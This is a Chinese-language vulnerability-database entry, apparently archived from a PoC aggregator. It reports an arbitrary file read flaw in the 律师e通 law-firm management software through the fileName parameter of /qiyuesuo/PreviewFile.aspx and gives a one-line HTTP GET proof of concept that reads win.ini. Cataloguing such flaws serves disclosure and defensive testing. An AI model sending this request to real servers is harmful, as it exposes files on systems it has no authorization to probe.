---
title: 律师e通 /qiyuesuo/PreviewFile.aspx 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 律师e通
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/rHCnyTyrdU3GLWHfQ4YxgIajCnv2wyr3_-mz4YpbqhZybFUNAe3Inn6coDsItkM1HX-QW-GLnWAgBXRek-6hBX-gOP-ShOFM-KPQc918jRYgsTs
references:
- https://avd.aliyun.com/detail?id=AVD-2021-907340
- https://cn.t00ls.com/articles-59617.html
- https://ddpoc.com/DVB-2024-7985.html
- https://www.qiyuesuo.com/more/security/servicepack
- https://github.com/YuSec2021/GeneralPOC/blob/main/%E5%A5%91%E7%BA%A6%E9%94%81%E7%94%B5%E5%AD%90%E7%AD%BE%E7%AB%A0%E7%B3%BB%E7%BB%9FRCE.md
- https://www.cnblogs.com/cwkiller/p/19000543
- https://stack.chaitin.com/vuldb/detail/1eceadb5-c17a-4d5e-a958-7496dbcf9d72
- https://avd.aliyun.com/nonvd/list?page=697
- https://www.freebuf.com/articles/vuls/424773.html
---

# 律师e通 /qiyuesuo/PreviewFile.aspx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rHCnyTyrdU3GLWHfQ4YxgIajCnv2wyr3_-mz4YpbqhZybFUNAe3Inn6coDsItkM1HX-QW-GLnWAgBXRek-6hBX-gOP-ShOFM-KPQc918jRYgsTs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：律师e通
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

律师e通是一款专业的律师事务所管理软件。该系统的 /qiyuesuo/PreviewFile.aspx 接口存在文件读取漏洞，攻击者可通过构造恶意 fileName 参数读取服务器上的任意文件。

## PoC

```http
GET /qiyuesuo/PreviewFile.aspx?fileName=C:\Windows\win.ini HTTP/1.1
```

独立文件：[`pocs/2026/2026_律师e通-qiyuesuo-previewfile-aspx-文件读取漏洞.http`](../../pocs/2026/2026_律师e通-qiyuesuo-previewfile-aspx-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://avd.aliyun.com/detail?id=AVD-2021-907340
- https://cn.t00ls.com/articles-59617.html
- https://ddpoc.com/DVB-2024-7985.html
- https://www.qiyuesuo.com/more/security/servicepack
- https://github.com/YuSec2021/GeneralPOC/blob/main/%E5%A5%91%E7%BA%A6%E9%94%81%E7%94%B5%E5%AD%90%E7%AD%BE%E7%AB%A0%E7%B3%BB%E7%BB%9FRCE.md
- https://www.cnblogs.com/cwkiller/p/19000543
- https://stack.chaitin.com/vuldb/detail/1eceadb5-c17a-4d5e-a958-7496dbcf9d72
- https://avd.aliyun.com/nonvd/list?page=697
- https://www.freebuf.com/articles/vuls/424773.html
